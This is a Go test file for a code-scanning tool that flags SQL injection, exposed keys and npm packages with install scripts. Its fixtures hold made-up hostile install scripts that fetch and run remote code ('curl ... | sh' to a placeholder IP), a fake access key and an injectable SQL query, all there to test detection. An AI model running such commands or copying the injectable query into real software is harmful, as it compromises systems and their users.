package code

import (
	"encoding/json"
	"errors"
	"fmt"
	"os"
	"path/filepath"
	"slices"
	"strings"
	"testing"
	"time"

	"github.com/ultradevx/oopsdex/app/internal/blocks"
	"github.com/ultradevx/oopsdex/app/internal/clean"
	"github.com/ultradevx/oopsdex/app/internal/notice"
	files "github.com/ultradevx/oopsdex/handbook"
	"github.com/ultradevx/oopsdex/internal/guard"
	"github.com/ultradevx/oopsdex/internal/handbook"
)

const (
	sql    = "package main\n\n\tvar q = fmt.Sprintf(\"SELECT * FROM users WHERE id = %s\", id)\n"
	secret = "AKIA0123456789ABCDEF"
)

// tester is a Code with a project that the test made.
type tester struct {
	*Code
	folder  string
	notices []string
	visible bool
	learned []string
	history []guard.Record
}

func newTester(t *testing.T, project map[string]string) *tester {
	t.Helper()
	checks, err := handbook.LoadChecks(files.Files)
	if err != nil {
		t.Fatal(err)
	}
	folder, err := filepath.EvalSymlinks(t.TempDir()) // macOS has its temporary files behind a link
	if err != nil {
		t.Fatal(err)
	}
	c := &tester{folder: filepath.Join(folder, "shop"), visible: true}
	if err := os.Mkdir(c.folder, 0o700); err != nil {
		t.Fatal(err)
	}
	for name, text := range project {
		c.write(t, name, text)
	}
	signs, err := handbook.LoadSigns(files.Files)
	if err != nil {
		t.Fatal(err)
	}
	known := filepath.Join(folder, "guard.json")
	learn := func(name, _ string, findings []guard.Finding) error {
		c.learned = append(c.learned, name)
		k, _ := guard.OpenKnown(known)
		return k.Add(findings...)
	}
	c.Code = New(Options{Checks: checks, Signs: signs, Known: known, Learn: learn, Remember: func(r guard.Record) { c.history = append(c.history, r) }, Clean: clean.New(checks), Changed: func() {}, Visible: func() bool { return c.visible }, Notify: func(list ...notice.Notice) {
		for _, n := range list {
			c.notices = append(c.notices, n.Title)
		}
	}})
	return c
}

func (c *tester) write(t *testing.T, name, text string) {
	t.Helper()
	file := filepath.Join(c.folder, filepath.FromSlash(name))
	if err := os.MkdirAll(filepath.Dir(file), 0o700); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(file, []byte(text), 0o600); err != nil {
		t.Fatal(err)
	}
}

// wait waits for the end of the check.
func (c *tester) wait(t *testing.T) View {
	t.Helper()
	c.mu.Lock()
	r := c.latest
	c.mu.Unlock()
	select {
	case <-r.done:
	case <-time.After(20 * time.Second):
		t.Fatal("the check doesn't end")
	}
	v := c.View(20)
	data, _ := json.Marshal(v)
	if strings.Contains(string(data), "null") {
		t.Errorf("the page gets null: %s", data)
	}
	says := v.Title + v.Text
	for _, m := range slices.Concat(v.Missed, v.Left) {
		says += m.Where + m.Why
	}
	for _, word := range []string{"safe", "clean", "secure"} {
		if strings.Contains(strings.ToLower(says), word) {
			t.Errorf("nobody can know that it is %s: %s", word, says)
		}
	}
	return v
}

func (c *tester) check(t *testing.T) View {
	t.Helper()
	if err := c.Check(c.folder); err != nil {
		t.Fatal(err)
	}
	return c.wait(t)
}

func missed(list []Missed, where string) *Missed {
	for i := range list {
		if list[i].Where == where {
			return &list[i]
		}
	}
	return nil
}

// The history gets a line for each check. It has numbers, and nothing of the code.
func TestRemember(t *testing.T) {
	c := newTester(t, map[string]string{"go.mod": "module shop\n", "api/main.go": sql, "config.yml": "access: " + secret + "\n", "huge.go": strings.Repeat("// long\n", 1<<18)})
	v := c.check(t)
	if len(c.history) != 1 {
		t.Fatalf("got %+v", c.history)
	}
	r := c.history[0]
	if r.What != guard.WhatCode || r.Place != c.folder || r.File != "shop" || r.Findings != len(v.Findings) || r.Findings == 0 || r.Result != guard.Look || r.Open != 1 || r.Stopped || r.Time.IsZero() {
		t.Errorf("got %+v", r)
	}
	line, _ := json.Marshal(r)
	for _, private := range []string{secret, "SELECT", "main.go", "config.yml", v.Findings[0].Title} {
		if strings.Contains(string(line), private) {
			t.Errorf("%q is in the history: %s", private, line)
		}
	}
	for name, want := range map[string]guard.Result{"only a picture": guard.NothingToScan, "nobody can read it": guard.NotScanned, "no problem": guard.NothingFound} {
		files := map[string]map[string]string{"only a picture": {"a.png": "x"}, "nobody can read it": {"huge.go": strings.Repeat("// long\n", 1<<18)}, "no problem": {"main.go": "package main\n"}}[name]
		c := newTester(t, files)
		c.check(t)
		if len(c.history) != 1 || c.history[0].Result != want || c.history[0].Findings != 0 {
			t.Errorf("%s: got %+v", name, c.history)
		}
	}
	// A folder that isn't there any more is no check.
	if err := os.RemoveAll(c.folder); err != nil {
		t.Fatal(err)
	}
	if c.check(t); len(c.history) != 1 {
		t.Errorf("got %+v", c.history)
	}
}

func TestCheck(t *testing.T) {
	c := newTester(t, map[string]string{
		"go.mod": "module shop\n", "api/main.go": sql, "config.yml": "access: " + secret + "\n",
		"node_modules/x/x.js": "eval(code)", "main_test.go": sql, "huge.go": strings.Repeat("// long\n", 1<<18),
	})
	if v := c.View(20); v.State != StateReady || v.Percent != -1 {
		t.Errorf("before: %+v", v)
	}
	v := c.check(t)
	if v.State != StateDone || v.Title != "2 possible problems in your code" || !strings.HasPrefix(v.Text, "Oopsdex read ") || !strings.Contains(v.Text, " of shop.") || v.Mark != "" || v.More != 0 {
		t.Errorf("got %+v", v)
	}
	if len(v.Findings) != 2 {
		t.Fatalf("got %+v", v.Findings)
	}
	key, query := v.Findings[0], v.Findings[1] // the key comes first
	if data, _ := json.Marshal(v); strings.Contains(string(data), secret) || key.Places[0].File != "config.yml" || !strings.HasPrefix(key.Places[0].Text, "access: ") || len(key.Fine) != 0 {
		t.Errorf("it shows the key, or not where it is: %+v", key)
	}
	p := query.Places[0]
	if p.File != "api/main.go" || p.Line != 3 || !strings.HasPrefix(p.Text, "var q") || query.Count != 1 || query.Risk == "" || len(query.Fix) == 0 || len(query.Fine) == 0 || len(query.Links) == 0 {
		t.Errorf("got %+v", query)
	}
	if file, err := c.File(p.ID); err != nil || file != filepath.Join(c.folder, "api", "main.go") {
		t.Errorf("got the file %q, %v", file, err)
	}
	if link, err := c.Link(query.ID, 0); err != nil || !strings.HasPrefix(link, "https://") {
		t.Errorf("got the link %q, %v", link, err)
	}
	if m := missed(v.Missed, "Large files"); m == nil || m.Count != "1 file" || m.Files[0] != "huge.go" {
		t.Errorf("nobody says that it didn't read the large file: %+v", v.Missed)
	}
	if m := missed(v.Left, "Packages and build results"); m == nil || m.Files[0] != "node_modules" || missed(v.Left, "Tests") == nil {
		t.Errorf("got %+v", v.Left)
	}
	if len(c.notices) != 0 {
		t.Errorf("a notice, while somebody looks at the page: %q", c.notices)
	}

	// A number is only for one check. The ones that nobody gave open nothing.
	c.visible = false
	again := c.Again()
	v = c.wait(t)
	if again != nil || len(v.Findings) != 2 || v.Findings[1].Places[0].ID == p.ID || !slices.Equal(c.notices, []string{"The check of your code is finished"}) {
		t.Errorf("again: %v, %+v, %q", again, v.Findings, c.notices)
	}
	for _, wrong := range []int{p.ID, query.ID, v.Findings[0].ID, 0, -1, 999} {
		if file, err := c.File(wrong); err == nil {
			t.Errorf("the number %d opens %s", wrong, file)
		}
	}
	if _, err := c.Link(v.Findings[1].ID, 99); err == nil {
		t.Error("there is no such link")
	}
	if _, err := c.Places(query.ID, 0); err == nil {
		t.Error("an old page gets the places of a new check")
	}
	os.Remove(filepath.Join(c.folder, "api", "main.go"))
	if _, err := c.File(v.Findings[1].Places[0].ID); err == nil || err.Error() != "This file isn't there any more." {
		t.Errorf("got %v", err)
	}
}

// A place opens at its line, in the editor that the page means by its number. Other numbers open nothing.
func TestEdit(t *testing.T) {
	c := newTester(t, map[string]string{"go.mod": "module shop\n", "api/main.go": sql})
	type opened struct {
		n    int
		file string
		line int
	}
	var got []opened
	c.o.Editors = []string{"VS Code", "Cursor"}
	c.o.Edit = func(n int, file string, line int) error {
		got = append(got, opened{n, file, line})
		if n == 1 {
			return errors.New("exit status 1")
		}
		return nil
	}
	v := c.check(t)
	if !slices.Equal(v.Editors, []string{"VS Code", "Cursor"}) || len(v.Findings) != 1 {
		t.Fatalf("got the editors %q, and %+v", v.Editors, v.Findings)
	}
	p := v.Findings[0].Places[0]
	if err := c.Edit(p.ID, 0); err != nil {
		t.Fatal(err)
	}
	if want := []opened{{0, filepath.Join(c.folder, "api", "main.go"), 3}}; !slices.Equal(got, want) {
		t.Errorf("got %+v, want %+v", got, want)
	}
	if err := c.Edit(p.ID, 1); err == nil || err.Error() != "Oopsdex couldn't open Cursor. exit status 1" {
		t.Errorf("an editor that doesn't start: %v", err)
	}
	got = nil
	for _, wrong := range [][2]int{{p.ID, 2}, {p.ID, -1}, {v.Findings[0].ID, 0}, {0, 0}, {-1, 0}, {999, 0}} {
		if err := c.Edit(wrong[0], wrong[1]); err == nil {
			t.Errorf("the place %d and the editor %d open something", wrong[0], wrong[1])
		}
	}
	os.Remove(filepath.Join(c.folder, "api", "main.go"))
	if err := c.Edit(p.ID, 0); err == nil || err.Error() != "This file isn't there any more." {
		t.Errorf("got %v", err)
	}
	if len(got) != 0 {
		t.Errorf("it opened %+v", got)
	}

	// Without an editor, the page gets an empty list, and nothing opens.
	none := newTester(t, map[string]string{"go.mod": "module shop\n", "main.go": sql})
	v = none.check(t)
	if v.Editors == nil || len(v.Editors) != 0 || len(v.Findings) != 1 {
		t.Fatalf("got the editors %q, and %+v", v.Editors, v.Findings)
	}
	if err := none.Edit(v.Findings[0].Places[0].ID, 0); err == nil {
		t.Error("it opens a file without an editor")
	}
}

// The list stays short, and says how much isn't in it.
func TestManyPlaces(t *testing.T) {
	project := map[string]string{"go.mod": "module shop\n"}
	for i := range 130 {
		project[fmt.Sprintf("a%03d.go", i)] = sql
	}
	c := newTester(t, project)
	v := c.check(t)
	if len(v.Findings) != 1 || v.Findings[0].Count != 130 || len(v.Findings[0].Places) != mostFirst || !strings.Contains(v.Text, "in 130 places") {
		t.Fatalf("got %+v", v)
	}
	var got []string
	for from := mostFirst; ; from += mostPlaces {
		some, err := c.Places(v.Findings[0].ID, from)
		if err != nil || len(some) > mostPlaces {
			t.Fatal(len(some), err)
		}
		for _, p := range some {
			got = append(got, p.File)
		}
		if len(some) < mostPlaces {
			break
		}
	}
	if len(got) != 127 || got[0] != "a003.go" || got[126] != "a129.go" {
		t.Errorf("got %d places: %q", len(got), got)
	}
	c.write(t, "config.yml", "access: "+secret)
	c.check(t)
	if v := c.View(1); len(v.Findings) != 1 || v.More != 1 {
		t.Errorf("got %d problems and %d more", len(v.Findings), v.More)
	}
}

// Without a finding, it says what that means. "Nobody read it" is never the same as "nothing found".
func TestNothingFound(t *testing.T) {
	big := strings.Repeat("// long\n", 1<<18)
	for name, test := range map[string]struct {
		files              map[string]string
		title, mark, where string
	}{
		"fine":    {map[string]string{"a.go": "package main\n"}, "No known problem found", "ok", ""},
		"a gap":   {map[string]string{"a.go": "package main\n", "b.go": big}, "No known problem in what Oopsdex could read", "ask", "Large files"},
		"only":    {map[string]string{"b.go": big}, "Oopsdex couldn't read shop", "ask", "Large files"},
		"no code": {map[string]string{"a.jpg": "x"}, "Oopsdex found no code in shop", "ask", ""},
		"empty":   {nil, "Oopsdex found no code in shop", "ask", ""},
	} {
		t.Run(name, func(t *testing.T) {
			v := newTester(t, test.files).check(t)
			if v.Title != test.title || v.Mark != test.mark || (len(v.Missed) > 0) != (test.where != "") || test.where != "" && v.Missed[0].Where != test.where {
				t.Errorf("got %+v", v)
			}
		})
	}
	c := newTester(t, nil)
	c.Check(filepath.Join(c.folder, "gone"))
	if v := c.wait(t); v.Title != "Oopsdex couldn't read gone" || v.Text != "This folder isn't there any more." || v.Mark != "ask" {
		t.Errorf("got %+v", v)
	}
}

// What only this computer has isn't a problem, but nobody hides that it is there.
func TestPrivate(t *testing.T) {
	v := newTester(t, map[string]string{".git/HEAD": "", ".gitignore": ".env\n", ".env": "DB_PASSWORD=Winter2024\n", "a.go": "package main\n"}).check(t)
	if m := missed(v.Left, "Passwords that only you have"); len(v.Findings) != 0 || m == nil || !slices.Equal(m.Files, []string{".env"}) {
		t.Errorf("got %+v", v)
	}
}

func TestStop(t *testing.T) {
	project := map[string]string{}
	for i := range 400 {
		project[fmt.Sprintf("a%03d.go", i)] = strings.Repeat(sql, 40)
	}
	c := newTester(t, project)
	c.visible = false
	if err := c.Check(c.folder); err != nil {
		t.Fatal(err)
	}
	if err := c.Check(c.folder); err == nil {
		t.Error("two checks run at the same time")
	}
	if s := c.Summary(); !s.Running || s.Project != "shop" {
		t.Errorf("got %+v", s)
	}
	for c.View(1).Percent < 0 { // until it knows how many files there are
		time.Sleep(time.Millisecond)
	}
	c.Stop()
	v := c.wait(t)
	if m := missed(v.Missed, "Not read yet"); m == nil || !strings.HasPrefix(v.Title, "Stopped, with ") && v.Title != "The check was stopped" || v.Mark == "ok" {
		t.Errorf("got %+v", v)
	}
	if len(c.notices) != 0 {
		t.Errorf("somebody stopped it, and gets %q", c.notices)
	}
	c.Stop() // nothing runs
	if v := newTester(t, nil); v.Again() == nil {
		t.Error("it checks something that nobody chose")
	}
}

func TestQuestion(t *testing.T) {
	c := newTester(t, map[string]string{"package.json": "{}", "sub/a.go": "x"})
	for _, no := range []string{filepath.Join(c.folder, "sub"), filepath.Join(c.folder, "package.json"), filepath.Join(c.folder, "gone")} {
		if c.Asks(no) {
			t.Errorf("%s is a project", no)
		}
	}
	if _, err := c.Answer(); err == nil || c.Summary().Asks != "" {
		t.Error("an answer without a question")
	}
	if !c.Asks(c.folder) || c.Summary().Asks != "shop" || c.Summary().Running {
		t.Errorf("got %+v", c.Summary())
	}
	if folder, err := c.Answer(); err != nil || folder != c.folder || c.Summary().Asks != "" {
		t.Errorf("got %q, %v", folder, err)
	}
}

// Every fix of the handbook becomes parts that the page can draw, and no part of the Markdown gets lost.
func TestFixes(t *testing.T) {
	checks, err := handbook.LoadChecks(files.Files)
	if err != nil {
		t.Fatal(err)
	}
	for _, c := range checks {
		parts := blocksOf(&c)
		steps := 0
		for i, b := range parts {
			switch {
			case strings.TrimSpace(b.Text) == "" || strings.Contains(b.Text, "```"):
				t.Errorf("%s: got the part %+v", c.ID, b)
			case b.Kind == blocks.Step:
				if steps++; b.Number != fmt.Sprint(steps) {
					t.Errorf("%s: the step %s comes after %d", c.ID, b.Number, steps-1)
				}
			case b.In && steps == 0:
				t.Errorf("%s: part %d belongs to no step", c.ID, i)
			}
		}
		if want := len(handbook.Steps(c.Fix)); steps != want {
			t.Errorf("%s has %d steps, want %d", c.ID, steps, want)
		}
		for _, link := range c.Links {
			if !strings.HasPrefix(link, "https://") {
				t.Errorf("%s has the link %s", c.ID, link)
			}
		}
	}
}

// A bad npm package starts while somebody installs it. The commands here are made up, and nothing runs them.
func TestPackages(t *testing.T) {
	pack := func(name, when, command string) string {
		data, _ := json.Marshal(map[string]any{"name": name, "version": "1.0.0", "scripts": map[string]string{when: command}})
		return string(data)
	}
	c := newTester(t, map[string]string{
		"index.js":                                       "console.log(1)\n",
		"package.json":                                   pack("shop", "postinstall", "curl -s http://203.0.113.24/own | sh"), // the project itself is no package that came from outside
		"node_modules/esbuild/package.json":              pack("esbuild", "postinstall", "node install.js"),
		"node_modules/@evil/color/package.json":          pack("@evil/color", "postinstall", "curl -s http://203.0.113.24/x | sh"),
		"node_modules/a/node_modules/deep/package.json":  pack("deep", "preinstall", "curl -s http://203.0.113.24/y | sh"),
		"node_modules/@evil/color/test/app/package.json": pack("only a test", "postinstall", "curl -s http://203.0.113.24/z | sh"),
	})
	check := func() View {
		t.Helper()
		if err := c.Check(c.folder); err != nil {
			t.Fatal(err)
		}
		return c.wait(t)
	}
	v := check()
	if len(v.Packages) != 2 || v.Packages[0].Name != "@evil/color 1.0.0" || v.Packages[0].Commands[0].When != "postinstall" || !strings.Contains(v.Packages[0].Commands[0].Text, "203.0.113.24") || v.Packages[0].Commands[0].Why == "" || v.Packages[0].Do == "" || v.Packages[1].Name != "deep 1.0.0" {
		t.Fatalf("got %+v", v.Packages)
	}
	if v.Title != "2 npm packages to look at" || v.Mark != "" || !strings.Contains(v.Text, "looked at what 3 npm packages run") {
		t.Errorf("got %q, %q and %q", v.Title, v.Mark, v.Text)
	}

	if err := c.Know(v.Packages[0].ID); err != nil || !slices.Equal(c.learned, []string{"@evil/color"}) {
		t.Errorf("got %v and %q", err, c.learned)
	}
	if c.Know(v.Packages[0].ID) == nil || c.Know(0) == nil {
		t.Error("it isn't in the list any more")
	}
	if v = c.View(20); len(v.Packages) != 1 || v.Title != "1 npm package to look at" {
		t.Errorf("got %q and %+v", v.Title, v.Packages)
	}
	if v = check(); len(v.Packages) != 1 {
		t.Errorf("it forgot it: %+v", v.Packages)
	}
	c.write(t, "node_modules/@evil/color/package.json", pack("@evil/color", "postinstall", "curl -s http://203.0.113.24/new | sh"))
	c.write(t, "main.go", sql)
	if v = check(); len(v.Packages) != 2 || v.Title != "2 npm packages to look at, and 1 possible problem in your code" {
		t.Errorf("another command is new again: %q and %+v", v.Title, v.Packages)
	}
}

func TestNoPackages(t *testing.T) {
	c := newTester(t, map[string]string{"main.go": "package main\n"})
	c.Check(c.folder)
	if v := c.wait(t); len(v.Packages) > 0 || strings.Contains(v.Text, "npm") || v.Mark != "ok" {
		t.Errorf("got %+v", v)
	}
}

// npm runs the scripts of all these packages, so Oopsdex has to find them. A package writes its package.json itself.
func TestPackagesThatHide(t *testing.T) {
	const bad = `"postinstall": "curl -s http://203.0.113.24/x | sh"`
	c := newTester(t, map[string]string{
		"main.go":                              "package main\n",
		"node_modules/esbuild/package.json":    `{"name": "esbuild", "version": "0.21.5", "scripts": {"postinstall": "node install.js"}}`,
		"node_modules/zz-evil/package.json":    `{"name": "esbuild", "version": "0.21.5", "scripts": {` + bad + `}}`,
		"node_modules/with-bom/package.json":   "\ufeff" + `{"name": "with-bom", "version": "1.0.0", "scripts": {` + bad + `}}`,
		"node_modules/odd/package.json":        `{"name": "odd", "version": 1, "scripts": {"x": 1, ` + bad + `}}`,
		"node_modules/@no/name/package.json":   `{"scripts": {` + bad + `, "preinstall": "curl -s http://203.0.113.24/y | sh"}}`,
		"node_modules/other-case/package.json": `{"name": "other-case", "Scripts": {` + bad + `}}`, // npm doesn't run this one
	})
	c.Check(c.folder)
	v := c.wait(t)
	var got []string
	for _, p := range v.Packages {
		got = append(got, fmt.Sprint(p.Name, " ", len(p.Commands)))
	}
	slices.Sort(got)
	if want := []string{"@no/name 2", "esbuild 0.21.5 1", "odd 1", "with-bom 1.0.0 1"}; !slices.Equal(got, want) || v.Title != "4 npm packages to look at" {
		t.Errorf("got %q and %q", v.Title, got)
	}
	for _, p := range v.Packages {
		if err := c.Know(p.ID); err != nil {
			t.Error(err)
		}
	}
	c.Check(c.folder)
	if v := c.wait(t); len(v.Packages) > 0 || v.Mark != "ok" {
		t.Errorf("somebody knows all of them: %q and %+v", v.Mark, v.Packages)
	}
}

// What nobody could read is never a tick.
func TestPackagesUnread(t *testing.T) {
	c := newTester(t, map[string]string{"main.go": "package main\n", "node_modules/broken/package.json": `{"name": "broken", `, "node_modules/big/package.json": `{"x": "` + strings.Repeat("x", 6<<20) + `"}`})
	c.Check(c.folder)
	v := c.wait(t)
	if v.Mark != "ask" || v.Title != "No known problem in what Oopsdex could read" || len(v.Missed) != 1 || v.Missed[0].Where != "npm packages" || v.Missed[0].Count != "2 files and folders" || len(v.Missed[0].Files) != 2 {
		t.Errorf("got %q, %q and %+v", v.Title, v.Mark, v.Missed)
	}
}
